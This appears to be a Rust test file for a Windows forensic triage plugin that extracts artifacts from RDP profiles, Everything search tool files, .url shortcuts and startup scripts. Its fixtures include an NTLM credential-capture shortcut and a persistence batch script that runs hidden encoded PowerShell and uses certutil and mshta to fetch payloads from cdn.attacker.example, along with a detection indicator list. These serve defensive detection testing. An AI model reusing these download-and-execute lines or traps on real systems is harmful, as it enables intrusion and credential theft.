use std::{
    io::Write,
    path::PathBuf,
    process::{Command, Stdio},
    sync::atomic::AtomicBool,
};

use martyrdom_windows_fast_triage::{
    CollectingSink, InputMessage, PLUGIN_ID, PLUGIN_VERSION, ParserConfig, PluginError,
    parse_input,
    time::{FILETIME_TICKS_PER_SECOND, FILETIME_UNIX_OFFSET_SECONDS},
};
use serde_json::{Map, Value, json};
use tempfile::TempDir;

fn make_input(id: &str, staged_path: PathBuf, source_path: &str) -> InputMessage {
    let mut metadata = Map::new();
    metadata.insert("source_path".into(), json!(source_path));
    InputMessage {
        input_id: id.into(),
        object_id: None,
        staged_path,
        companions: Vec::new(),
        metadata,
    }
}

fn encode_utf16le(text: &str, with_bom: bool) -> Vec<u8> {
    let mut out = Vec::new();
    if with_bom {
        out.extend_from_slice(&[0xFF, 0xFE]);
    }
    for unit in text.encode_utf16() {
        out.extend_from_slice(&unit.to_le_bytes());
    }
    out
}

fn make_filetime(unix_seconds: i64) -> u64 {
    ((i128::from(unix_seconds) + FILETIME_UNIX_OFFSET_SECONDS) * FILETIME_TICKS_PER_SECOND) as u64
}

#[test]
fn parses_utf16le_rdp_profile_with_all_key_settings() {
    let dir = TempDir::new().unwrap();
    let rdp_path = dir.path().join("Default.rdp");
    let content = concat!(
        "screen mode id:i:2\r\n",
        "full address:s:10.42.0.15:3390\r\n",
        "username:s:CORP\\jdoe\r\n",
        "gatewayhostname:s:rdgw.corp.example\r\n",
        "drivestoredirect:s:*\r\n",
        "redirectclipboard:i:1\r\n",
        "redirectsmartcards:i:0\r\n",
        "alternate shell:s:C:\\Tools\\admin.exe\r\n",
        "authentication level:i:2\r\n",
        "signature:s:AQABAAAA\r\n"
    );
    std::fs::write(&rdp_path, encode_utf16le(content, true)).unwrap();

    let source = r"C:\Users\Alice\Documents\Default.rdp";
    let input = make_input("rdp-1", rdp_path, source);
    let cancelled = AtomicBool::new(false);
    let mut sink = CollectingSink::default();

    let stats = parse_input(&input, &ParserConfig::default(), &cancelled, &mut sink).unwrap();
    assert_eq!(stats.artifacts, 1);
    assert_eq!(stats.warnings, 0);

    let art = &sink.artifacts[0];
    assert_eq!(art.artifact_type, "remote.rdp_profile");
    assert_eq!(art.category, "network");
    assert_eq!(art.sensitivity, "private");
    assert_eq!(art.attributes["full_address"], "10.42.0.15:3390");
    assert_eq!(art.attributes["target_host"], "10.42.0.15");
    assert_eq!(art.attributes["target_port"], 3390);
    assert_eq!(art.attributes["username"], r"CORP\jdoe");
    assert_eq!(art.attributes["gateway_hostname"], "rdgw.corp.example");
    assert_eq!(art.attributes["drive_store_redirect"], "*");
    assert_eq!(art.attributes["redirect_clipboard"], true);
    assert_eq!(art.attributes["redirect_smartcards"], false);
    assert_eq!(art.attributes["alternate_shell"], r"C:\Tools\admin.exe");
    assert_eq!(art.attributes["authentication_level"], 2);
    assert_eq!(art.attributes["screen_mode_id"], 2);
    assert_eq!(art.attributes["has_signature"], true);
    assert_eq!(art.attributes["encoding"], "utf-16le-bom");
    assert_eq!(art.attributes["user_profile"], "Alice");
    assert_eq!(art.provenance.parser, PLUGIN_ID);
    assert_eq!(art.provenance.parser_version, PLUGIN_VERSION);
}

#[test]
fn parses_everything_search_history_run_history_and_ini() {
    let dir = TempDir::new().unwrap();
    let ft1 = make_filetime(1_715_523_785); // 2024-05-12T14:23:05Z
    let ft2 = make_filetime(1_715_610_185); // 2024-05-13T14:23:05Z

    let search_path = dir.path().join("Search History.csv");
    let search_csv = format!(
        "Search,Search Count,Last Search Date\r\n\"password, \"\"corp\"\"\",4,{ft1}\r\n*.kdbx,2,{ft2}\r\n"
    );
    std::fs::write(&search_path, search_csv).unwrap();

    let cancelled = AtomicBool::new(false);
    let mut sink = CollectingSink::default();
    let stats = parse_input(
        &make_input(
            "ev-search",
            search_path,
            r"C:\Users\Alice\AppData\Roaming\Everything\Search History.csv",
        ),
        &ParserConfig::default(),
        &cancelled,
        &mut sink,
    )
    .unwrap();
    assert_eq!(stats.artifacts, 2);
    assert_eq!(sink.artifacts[0].artifact_type, "app.search_history");
    assert_eq!(
        sink.artifacts[0].attributes["source_artifact"],
        "everything_search_history"
    );
    assert_eq!(sink.artifacts[0].attributes["query"], "password, \"corp\"");
    assert_eq!(sink.artifacts[0].attributes["search_count"], 4);
    assert_eq!(
        sink.artifacts[0].timestamp.as_deref(),
        Some("2024-05-12T14:23:05Z")
    );
    assert_eq!(sink.artifacts[1].attributes["query"], "*.kdbx");
    assert_eq!(
        sink.artifacts[1].timestamp.as_deref(),
        Some("2024-05-13T14:23:05Z")
    );

    // Run History.csv
    let run_path = dir.path().join("Run History.csv");
    let run_csv = format!(
        "Filename,Run Count,Last Run Date\r\nC:\\Users\\Alice\\Tools\\rclone.exe,7,{ft2}\r\n"
    );
    std::fs::write(&run_path, run_csv).unwrap();
    let mut run_sink = CollectingSink::default();
    let run_stats = parse_input(
        &make_input(
            "ev-run",
            run_path,
            r"C:\Users\Alice\AppData\Roaming\Everything\Run History.csv",
        ),
        &ParserConfig::default(),
        &cancelled,
        &mut run_sink,
    )
    .unwrap();
    assert_eq!(run_stats.artifacts, 1);
    assert_eq!(
        run_sink.artifacts[0].attributes["source_artifact"],
        "everything_run_history"
    );
    assert_eq!(
        run_sink.artifacts[0].attributes["filename"],
        r"C:\Users\Alice\Tools\rclone.exe"
    );
    assert_eq!(run_sink.artifacts[0].attributes["run_count"], 7);

    // Everything.ini
    let ini_path = dir.path().join("Everything.ini");
    let ini = concat!(
        "[Everything]\r\n",
        "exclude_folders=\"C:\\Windows\\WinSxS\",\"C:\\Staging\"\r\n",
        "exclude_files=*.tmp\r\n",
        "exclude_list_enabled=1\r\n",
        "etp_server_enabled=1\r\n",
        "etp_server_port=2121\r\n",
        "etp_server_username=exfil\r\n",
        "http_server_enabled=1\r\n",
        "http_server_port=8080\r\n",
        "http_server_allow_file_download=1\r\n"
    );
    std::fs::write(&ini_path, ini).unwrap();
    let mut ini_sink = CollectingSink::default();
    let ini_stats = parse_input(
        &make_input(
            "ev-ini",
            ini_path,
            r"C:\Users\Alice\AppData\Roaming\Everything\Everything.ini",
        ),
        &ParserConfig::default(),
        &cancelled,
        &mut ini_sink,
    )
    .unwrap();
    assert_eq!(ini_stats.artifacts, 1);
    let art = &ini_sink.artifacts[0];
    assert_eq!(art.artifact_type, "app.search_history");
    assert_eq!(art.attributes["source_artifact"], "everything_config");
    assert_eq!(art.attributes["etp_server_enabled"], true);
    assert_eq!(art.attributes["etp_server_port"], 2121);
    assert_eq!(art.attributes["http_server_enabled"], true);
    assert_eq!(art.attributes["http_server_port"], 8080);
    assert_eq!(art.attributes["remote_server_active"], true);
    assert_eq!(
        art.attributes["exclude_folders"],
        "\"C:\\Windows\\WinSxS\",\"C:\\Staging\""
    );
}

#[test]
fn parses_url_shortcuts_and_flags_ntlm_traps() {
    let dir = TempDir::new().unwrap();
    let trap_path = dir.path().join("invoice.url");
    let trap_content = concat!(
        "[InternetShortcut]\r\n",
        "URL=file://198.51.100.10/share/invoice.pdf\r\n",
        "IconFile=\\\\198.51.100.10@SSL\\DavWWWRoot\\icon.ico\r\n",
        "IconIndex=0\r\n",
        "WorkingDirectory=C:\\Users\\Alice\\Desktop\r\n",
        "HotKey=1601\r\n"
    );
    std::fs::write(&trap_path, trap_content).unwrap();

    let cancelled = AtomicBool::new(false);
    let mut sink = CollectingSink::default();
    parse_input(
        &make_input(
            "url-trap",
            trap_path,
            r"C:\Users\Alice\Desktop\invoice.url",
        ),
        &ParserConfig::default(),
        &cancelled,
        &mut sink,
    )
    .unwrap();

    let art = &sink.artifacts[0];
    assert_eq!(art.artifact_type, "windows.internet_shortcut");
    assert_eq!(
        art.attributes["url"],
        "file://198.51.100.10/share/invoice.pdf"
    );
    assert_eq!(
        art.attributes["icon_file"],
        r"\\198.51.100.10@SSL\DavWWWRoot\icon.ico"
    );
    assert_eq!(art.attributes["icon_index"], 0);
    assert_eq!(art.attributes["hot_key"], "1601");
    assert_eq!(art.attributes["suspicious_ntlm_trap"], true);
    assert_eq!(
        art.attributes["ntlm_trap_reasons"]
            .as_array()
            .unwrap()
            .len(),
        2
    );

    // Benign HTTPS shortcut is not flagged as NTLM trap
    let benign_path = dir.path().join("docs.url");
    std::fs::write(
        &benign_path,
        "[InternetShortcut]\r\nURL=https://example.org/docs\r\n",
    )
    .unwrap();
    let mut sink2 = CollectingSink::default();
    parse_input(
        &make_input("url-ok", benign_path, r"C:\Users\Alice\Desktop\docs.url"),
        &ParserConfig::default(),
        &cancelled,
        &mut sink2,
    )
    .unwrap();
    assert_eq!(sink2.artifacts[0].attributes["suspicious_ntlm_trap"], false);
}

#[test]
fn analyzes_startup_scripts_for_indicators_urls_and_unc_paths() {
    let dir = TempDir::new().unwrap();
    let script_path = dir.path().join("updater.bat");
    let script = concat!(
        "@echo off\r\n",
        "REM persistence launcher\r\n",
        "powershell.exe -WindowStyle Hidden -ExecutionPolicy Bypass -enc SQBFAFgA\r\n",
        "certutil -urlcache -f https://cdn.attacker.example/stage2.bin C:\\Temp\\s.bin\r\n",
        "copy \\\\filesrv01\\public\\payload.dll C:\\Temp\\p.dll\r\n",
        "mshta https://cdn.attacker.example/run.hta\r\n"
    );
    std::fs::write(&script_path, script).unwrap();

    let source = r"C:\Users\Alice\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\updater.bat";
    let cancelled = AtomicBool::new(false);
    let mut sink = CollectingSink::default();
    let stats = parse_input(
        &make_input("start-1", script_path, source),
        &ParserConfig::default(),
        &cancelled,
        &mut sink,
    )
    .unwrap();

    assert_eq!(stats.artifacts, 1);
    let art = &sink.artifacts[0];
    assert_eq!(art.artifact_type, "os.startup_script");
    assert_eq!(art.category, "persistence");
    assert_eq!(art.attributes["script_type"], "bat");
    assert_eq!(art.attributes["startup_scope"], "user");
    assert_eq!(art.attributes["line_count"], 7);
    assert_eq!(art.attributes["suspicious"], true);
    assert_eq!(art.attributes["sha256"].as_str().unwrap().len(), 64);

    let indicators: Vec<&str> = art.attributes["suspicious_indicators"]
        .as_array()
        .unwrap()
        .iter()
        .map(|v| v.as_str().unwrap())
        .collect();
    assert!(indicators.contains(&"encoded_command"));
    assert!(indicators.contains(&"powershell"));
    assert!(indicators.contains(&"certutil"));
    assert!(indicators.contains(&"mshta"));
    assert!(indicators.contains(&"hidden_window"));
    assert!(indicators.contains(&"execution_policy_bypass"));

    let urls: Vec<&str> = art.attributes["urls"]
        .as_array()
        .unwrap()
        .iter()
        .map(|v| v.as_str().unwrap())
        .collect();
    assert!(urls.contains(&"https://cdn.attacker.example/stage2.bin"));
    assert!(urls.contains(&"https://cdn.attacker.example/run.hta"));

    let uncs: Vec<&str> = art.attributes["unc_paths"]
        .as_array()
        .unwrap()
        .iter()
        .map(|v| v.as_str().unwrap())
        .collect();
    assert!(uncs.contains(&r"\\filesrv01\public\payload.dll"));
}

#[test]
fn rejects_malformed_inputs_and_runs_jsonl_stdio_protocol() {
    let dir = TempDir::new().unwrap();
    let bad_rdp = dir.path().join("broken.rdp");
    std::fs::write(&bad_rdp, "this is not an rdp file").unwrap();

    let cancelled = AtomicBool::new(false);
    let mut sink = CollectingSink::default();
    let err = parse_input(
        &make_input("bad-rdp", bad_rdp.clone(), r"C:\Users\Alice\broken.rdp"),
        &ParserConfig::default(),
        &cancelled,
        &mut sink,
    )
    .unwrap_err();
    assert!(matches!(err, PluginError::Malformed(_)));

    let good_url = dir.path().join("share.url");
    std::fs::write(
        &good_url,
        "[InternetShortcut]\r\nURL=\\\\10.0.0.5\\share\\doc.lnk\r\n",
    )
    .unwrap();

    let bin = env!("CARGO_BIN_EXE_martyrdom-windows-fast-triage");
    let mut child = Command::new(bin)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap();

    {
        let stdin = child.stdin.as_mut().unwrap();
        let frames = [
            json!({"type": "start", "protocol": "martyrdom.plugin/v1", "run_id": "r-triage"}),
            json!({
                "type": "input",
                "input_id": "in-url",
                "staged_path": good_url,
                "metadata": {"source_path": "C:\\Users\\Alice\\Desktop\\share.url"}
            }),
            json!({
                "type": "input",
                "input_id": "in-bad",
                "staged_path": bad_rdp,
                "metadata": {"source_path": "C:\\Users\\Alice\\broken.rdp"}
            }),
            json!({"type": "finish"}),
        ];
        for frame in frames {
            writeln!(stdin, "{frame}").unwrap();
        }
    }

    let output = child.wait_with_output().unwrap();
    assert!(
        output.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&output.stderr)
    );
    let responses: Vec<Value> = String::from_utf8(output.stdout)
        .unwrap()
        .lines()
        .map(|l| serde_json::from_str(l).unwrap())
        .collect();

    assert_eq!(responses[0]["type"], "ready");
    let artifacts: Vec<&Value> = responses
        .iter()
        .filter(|v| v["type"] == "artifact")
        .collect();
    assert_eq!(artifacts.len(), 1);
    assert_eq!(artifacts[0]["artifact"]["type"], "windows.internet_shortcut");
    assert_eq!(
        artifacts[0]["artifact"]["attributes"]["suspicious_ntlm_trap"],
        true
    );
    assert!(responses.iter().any(|v| {
        v["type"] == "error"
            && v["input_id"] == "in-bad"
            && v["code"] == "MALFORMED_INPUT"
            && v["recoverable"] == true
    }));
}
